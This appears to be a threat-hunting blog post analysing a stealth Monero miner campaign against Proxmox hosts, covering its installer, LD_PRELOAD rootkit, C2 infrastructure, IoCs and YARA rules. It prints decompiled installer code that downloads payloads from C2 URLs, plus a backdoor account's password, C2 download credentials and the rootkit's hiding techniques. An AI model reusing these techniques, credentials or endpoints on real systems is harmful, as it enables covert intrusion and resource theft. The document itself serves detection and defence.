---
authors: Qurti, Miikie, Wok, Beano 
date: 2026-12-18
title: Nanohider - The Invisible Crypto Miner
event: Threat Hunting
blurb: Reversing a stealth crypto miner, and exposing the campaign behind it.
---



### What happened? - Down the rabbit hole we go!
Bots brute forcing Proxmox account credentials..
Botnets from all over the world bruting and bruting as usual nothing new...
```
Dec 17 12:46:49 pve1 pvedaemon[22418]: authentication failure; rhost=::ffff:[redacted] user=root@pam msg=Authentication failure
```
The logs show failed password attempts and a lot of them. Nothing new. You brush it off and  continue with your day, since you're using a secure password that's practically impossible to brute force regardless of the attempts. It doesn't appear in any password lists, and it's not predictable. It's even 30+ characters long with multiple special characters and numbers. On top of that your machine is up-to-date. It would take till the end of the universe to successfully guess your password..

So you're safe....? 

uh, wtf is that?

```
Dec 17 12:53:40 pve1 pvedaemon[22416]: <root@pam> successful auth for user 'root@pam'
```

???

The attacker never needed your password in the first place...?


### Attack Chain
![attack-chain](https://i.imgur.com/cD7TD8n.png)

## Stage 1 - Botnet initial entry (0 day exploit)
Our idea of the initial vector at the time is thready at best, but by rule of elimination we've managed to understand that some sort of initial access flaw likely exists within the authentication systems, possible angles could be ticket validation bypass, or something downstream via a kernel-exploitation chain or even within the networking stack. A zeroday is what we think is the case, but there is no circumstantial evidence of it as we lack some crucial artifacts & exact/detailed logs due to victim panicking and wiping the system too quickly without preserving all the crucial data.

The reason for this line of thought is because we don't see any signs of compromise of the victim's host externally, server hardware was recently bought, his host machine is recently setup, the proxmox installation was latest to date at the time and the password was created by...random slamming of the keyboard, while being 30+ characters long and it was locked with *passwd -l*. 


## Stage 2 - Installer 
The installer does various things. First of all if the `-sshd` flag is passed and it's running as root it'll attempt to full installation, the installer starts by moving files and changing file attributes. After doing this it attempts to download a file from its C2 to `/usr/log` and runs it once. Third, it ensures ssh is running, creates a cronjob, runs the cronjob and creates a backdoor user with username `systemd` and pass `systemd.sshdd.so`. Next the installer checks if various files exists, if they do not it downloads them and it also checks which "script" variant it should download based on a simple cpu thread count check which you can see below.
```
        cpus = get_cpu_count();
        url = C2_URL_SCRIPT;
        if (cpus < 0x69) {                       /* < 105 */
            printf("Detected %ld CPUs -> downloading SCRIPT_URL\n", cpus);
        } else {
            url = C2_URL_SCRIPT2;                 /* heavy box variant */
            printf("Detected %ld CPUs -> downloading SCRIPTTWO_URL\n", cpus);
        }
        download_file(url, P_SCRIPT);
        unset_immutable(P_SCRIPT);
        set_executable_permissions(P_SCRIPT, 0755);
    }
}

static long get_cpu_count(void)
{
    FILE *f;
    char line[256];
    int count = 0;
    long n = sysconf(_SC_NPROCESSORS_ONLN);

    if (n < 1) {
        f = fopen("/proc/cpuinfo", "r");
        if (f == NULL)
            return 1;
        while (fgets(line, sizeof(line), f) != NULL) {
            if (strncmp(line, "processor", 9) == 0)
                count++;
        }
        fclose(f);
        return count > 0 ? count : 1;
    }
    return n;
}
```
Luckily for us, this is a really simple check that we can spoof easily. 
```
long sysconf(int name)
{
    static long (*real_sysconf)(int) = NULL;

    if (!real_sysconf)
        real_sysconf = dlsym(RTLD_NEXT, "sysconf");

    if (name == _SC_NPROCESSORS_ONLN)
        return 108;

    return real_sysconf(name);
}
```
With our small bypass, the installer now thinks our machine has 108 cpu threads currently online. This makes it attempt to install the miner payload designed for more powerful and high end servers. So we can run `sudo LD_PRELOAD=$PWD/spoof.so ./a.elf -sshd` to make the binary think its being ran on a high end server.

The installer picks the build by a certain core counter, if <=104 CPUs, it downloads ``/var/log/log`` from ``/downloads/log`` (the endpoint of TA infra), and if >=105 CPUs, it downloads ``/var/log/log`` but from ``/downloads/limit/log``

## Stage 3 - Rootkit Capabilities, Defense Evasion & The Cryptominer 

### The Rootkit | Persistence
In preparation of the crypto miner, a userland rootkit is deployed to hide all things done by the miner. It hooks libc and filters a variety of functions so that the miner and its processes are not visible to the user. It also makes sure to keep itself (`/usr/local/lib/sshd.so`) in `/etc/ld.so.preload` and uses its hooks to prevent all commands from tampering with these. If ``/usr/bin/log`` is deleted, it instead restarts with the miner binaries directly from their locations. 

It also respawns from every process; a constructor runs inside every dynamically linked process that starts. So any such command such as ``ls``, ``ps`` do restart it if the process is down, duplicate processes are killed and only the oldest are kept alive. 

### Defense Evasion

**The host starts lying to the user**, literally. When a program lists ``/proc``, every process ID's name that contains **log** is literally removed from the process list, effectively hiding the processes from the user, these processes are not visible from `ps`, `top`, `htop` & `pgrep`. 

It also fakes the victim's CPU-usage, when anything tries to read `/proc/stat`, the rootkit adds up the miner's ticks and moves them from "Used" -> "Idle", so the host looks like it's idle even when it's mining. It does leave fingerprints though; 

  ```
  real:    cpu  200000 0 40000 600000 …
  hooked:  cpu  010540 0 40000 789460 …
  ```

### The Cryptominer
So, the cryptominer has been identified as ``/var/log/log``. Within the rootkit's hidelist, the cryptominer's pool configuration was recovered.

- `pool.supportxmr[.]com:9000`
- `167.17.47[.]138:5555`
- `2.57.241[.]243`
- `141.95.72[.]59`
- `139.99.125[.]38`
- `139.99.123[.]196`

It starts from the `@reboot` cron, from the installer, every process is called `log` so it is hiding all of these processes at once in proc.

## Stage 4 - Mapping Threat Actor Infrastructure

When trying to get a view on the scale of things, we ran into a dead end after linking payloads/ips, however this gave us the IP address `2[.]57[.]241[.]243`. 
Luckily for us, the main installer payload hosted on this IP had already been reported on urlhaus. This installer binary was almost exactly the same as the original installer we started with but it used a different IP to download payloads from, and the payloads required authentication which we initially didnt need for the first installer. 
When doing dynamic analysis nothing jumped out, it was only after revisiting the analysis a few hours later that we noticed one of the biggest clues we would ever find.
One of files it tried to download from `hxxp://2[.]57[.]241[.]243/cretin/sshd/ubuntu/log` had failed and showed us an error page for a completely different IP address! When looking at the IP in question `171[.]22[.]131[.]189` it initially had a clean reputation, however, it was serving many payloads we had encountered before along with an extra surprise on port 9090.
![mini-infra-diagram](https://i.imgur.com/yTTvff0.png)

`171[.]22[.]131[.]189:9090` seems to be serving some form of proxy/tunneling related service, the 62.X.X.X IPs that it lists as "offers" are IPs that have a reputation of trying to exploit and attack other servers. That is if you want to believe VirusTotal at least. 

```
[{"id":"main","host":"171.22.131.189","port":8888,"healthy":true,"failures":0,"last_used":"2026-12-19T21:26:11.066855983Z"},
{"id":"offer-c","host":"62.60.130.237","port":8888,"healthy":true,"failures":0,"last_used":"2026-12-19T21:26:14.436443724Z"},
{"id":"offer-b","host":"62.60.130.193","port":8888,"healthy":true,"failures":0,"last_used":"2026-12-19T21:25:49.278626045Z"},
{"id":"localhost","host":"","port":0,"healthy":true,"failures":0,"last_used":"0001-01-01T00:00:00Z"}]
```

## Conclusion
As of now, we still have a few unknowns left to solve; the initial vector and who we can attribute this incident to(In case we do figure out the exact missing details somehow(unlikely as we can't see the detailed data that was passed in the authentication request), we'll publish a sequel to this blog.). The payloads recovered showed us various comments in multiple languages with almost little to no change in the payload code itself, in languages of Romanian and Chinese. 


### Extra - Vulnerabilities we found in Proxmox
While triaging and looking for any angles that they could've used we managed to find & report 2 valid vulnerabilities in Proxmox. Proxmox security released fixes for PSA-2026-00140-1 &
PSA-2026-00141-1!

PSA-2026-00140-1:
- PAM authentication bypass affecting Proxmox VE, Backup Server (PBS), Mail Gateway (PMG), and Datacenter Manager (PDM).

![image-proxmox-vuln1](https://i.imgur.com/HXaXVJp.png)

PSA-2026-00141-1:
- PAM authentication flaw caused by improper error handling, which could let an attacker log in as a different user

![image-proxmox-vuln2](https://i.imgur.com/L9LNSXy.png)


### C2 IP & IoCs

-`77[.]221[.]157[.]206`
-`hxxp://77[.]221[.]157[.]206/downloads/sshdd.so` -> Defense Evasion
-`hxxp://77[.]221[.]157[.]206/downloads/sshd/log` -> Unknown Sample
-`hxxp://77[.]221[.]157[.]206/downloads/log`      -> Miner 
-`hxxp://77[.]221[.]157[.]206/downloads/limit/log`-> Miner
-`hxxp://77[.]221[.]157[.]206/downloads/god/log`  -> Unknown Sample

-`1f5bceb42737beb9f278c6adedeba8458838e09e` - C2 TLS Cerificate (443) - Samsung SDS



### Network IoCs

- `pool.supportxmr[.]com:9000` ]
- `167[.]17[.]47[.]138:5555` ]
- `2[.]57[.]241[.]243` ] 
- `141[.]95[.]72[.]59` ] ----> All 6 of these network IoCs are linked.
- `139[.]99[.]125[.]38` ] 
- `139[.]99[.]123[.]196` ] 


*The 6 IoCs were pool configuration recovered from the rootkit's hide list, these indicators are actively hidden by the rootkit to stop them from being seen at runtime.*
```
171[.]22[.]131[.]189 nmap scan results:

22/tcp   open     ssh          OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)                         
80/tcp   open     http         Apache httpd 2.4.41 ((Ubuntu))
8788/tcp open     unknown
9090/tcp open     http         Golang net/http server
9878/tcp open     http         Golang net/http server 
```

```
77[.]221[.]157[.]206 nmap scan results:

22/tcp | OpenSSH 9.6p1 Ubuntu-3ubuntu13.5
443/tcp | TLS with Samsung SDS certificate
2096/tcp, 32220/tcp | Go net/http servers
80/tcp | The payload server the installer actually uses
```

The payload uses plain HTTP, with the fixed `/downloads/x` paths + no authentication. However, we were also able to uncover different IPs serving similar payloads, some of these did require authentication.
`2[.]57[.]241[.]243` required authentication for payload downloads, credentials: `admin:systemd.so.sshddd`


### File-based IoCs

``sshdd.so`` - MD5: ``0c7d0d028723ee1cddd1a2251b541cad``
``a.elf``/``proxinstaller.elf`` - MD5: ``a87deafd9b4b8c4aa6fe93e2eb9eec4c``


### Sandbox & Malware Analysis


Installer:
- https://www.virustotal.com/gui/file/c8e59338f471e255a40e13ef810db7db98ce018e417211ca0bdf90ef8cdd3894/detection
- https://app.any.run/tasks/67196875-d2cd-4ef3-bfb4-b19791ff5c85/
- https://app.any.run/tasks/934a018b-231a-4e14-b568-8b386f6968ba/

Userland rootkit(hider)
- https://www.virustotal.com/gui/file/781397b77fe46c3aeea2087584860eb5125b332d8e875c0d2f4b8f57a1b6ad6c/detection

Crypto-miner
- https://www.virustotal.com/gui/file/5d157f785fac597808a83addac05d4f25c75ac33bc7820ce7912b14cf53453a6/detection
- https://www.virustotal.com/gui/file/6d1bccc87632811b41d3f1300d1ff181b3c72d13bcbe14985905f95d48787699/detection






### Yara rules to detect the artifacts we found

- ``proxinstaller.elf`` aka internally as ``a.elf`` - SHA256: ``c8e59338f471e255a40e13ef810db7db98ce018e417211ca0bdf90ef8cdd3894`` (Dropper/Installer)
- ``sshdd.so`` - SHA256: ``781397b77fe46c3aeea2087584860eb5125b332d8e875c0d2f4b8f57a1b6ad6c`` (Defense Evasion, Process Hiding)

#### YARAhub links to our rules

- https://yaraify.abuse.ch/yarahub/rule/Linux_Installer_SystemdSshdd_Watchdog/
- https://yaraify.abuse.ch/yarahub/rule/Linux_ldpreload_sshdd_reference/
- https://yaraify.abuse.ch/yarahub/rule/Linux_Rootkit_sshdd_ldpreload_MinerHider/




```rule Linux_Installer_SystemdSshdd_Watchdog
{
    meta:
        author      = "l3ak"
        description = "ELF installer/watchdog that plants /usr/local/lib/sshdd.so via ld.so.preload and a 'systemd' backdoor account (pinyin error strings)"
        sha256      = "c8e59338f471e255a40e13ef810db7db98ce018e417211ca0bdf90ef8cdd3894"
        date        = "2026-12-18"
    strings:
        $p1 = "/usr/local/lib/sshdd.so" ascii
        $p2 = "systemd.sshdd.so" ascii
        $p3 = "systemd ALL=(ALL) NOPASSWD:ALL" ascii
        $p4 = "unamexxaspyth" ascii
        $p5 = "mv /usr/bin/chattr /usr/bin/keywords" ascii
        $p6 = "mv /usr/bin/pgrep /usr/bin/key" ascii
        $p7 = "SYSTEMD: %s WORKS PERFECTLY" ascii
        $p8 = "SCRIPTTWO_URL" ascii
        $z1 = "zhengzai xiazai sshdd.so" ascii
        $z2 = "zhengzai yunxing god log" ascii
        $z3 = "wenjian xiazai chenggong" ascii
        $u1 = "/downloads/god/log" ascii
        $u2 = "/downloads/limit/log" ascii
    condition:
        uint32(0) == 0x464c457f and filesize < 2MB and
        ( ($p1 and $p2) or 4 of ($p*) or (2 of ($z*) and 1 of ($u*)) )
}
```

```rule Linux_ldpreload_sshdd_reference
{
    meta:
        author      = "l3ak"
        description = "Any file (script, loader, config) referencing the sshdd.so preload path together with the backdoor password or C2 download paths"
    strings:
        $a = "/usr/local/lib/sshdd.so" ascii
        $b = "systemd.sshdd.so" ascii
        $c = "77.221.157.206" ascii
        $d = "/downloads/god/log" ascii
    condition:
        filesize < 20MB and $a and 1 of ($b, $c, $d)
}
```


```rule Linux_Rootkit_sshdd_ldpreload_MinerHider
{
    meta:
        author      = "l3ak"
        description = "sshdd.so: LD_PRELOAD userland rootkit hiding 'log' XMR miner processes, CPU ticks in /proc/stat, and its own files; respawns /usr/bin/log -sshd"
        sha256      = "781397b77fe46c3aeea2087584860eb5125b332d8e875c0d2f4b8f57a1b6ad6c"
        date        = "2026-12-19"
    strings:
        $e1 = "_SSHDD_CHILD" ascii
        $e2 = "/var/run/sshdd.lock" ascii
        $e3 = "/usr/bin/log -sshd" ascii
        $e4 = "ensure_singleton_all" ascii
        $e5 = "spawn_target_background" ascii
        $e6 = "filter_dents64" ascii
        $e7 = "checkFilterProcess" ascii
        $e8 = "%0*lu" ascii
        $m1 = "pool.supportxmr.com" ascii
        $m2 = "167.17.47.138:5555" ascii
        $m3 = "2.57.241.243" ascii
        $f1 = "/usr/local/lib/sshdd.so" ascii
        $f2 = "/etc/ld.so.preload" ascii
        $f3 = "renameat2-new" ascii
    condition:
        uint32(0) == 0x464c457f and uint16(0x10) == 3 and filesize < 1MB and
        ( ($e1 and $e2) or 4 of ($e*) or (1 of ($m*) and 2 of ($f*)) )
}
```



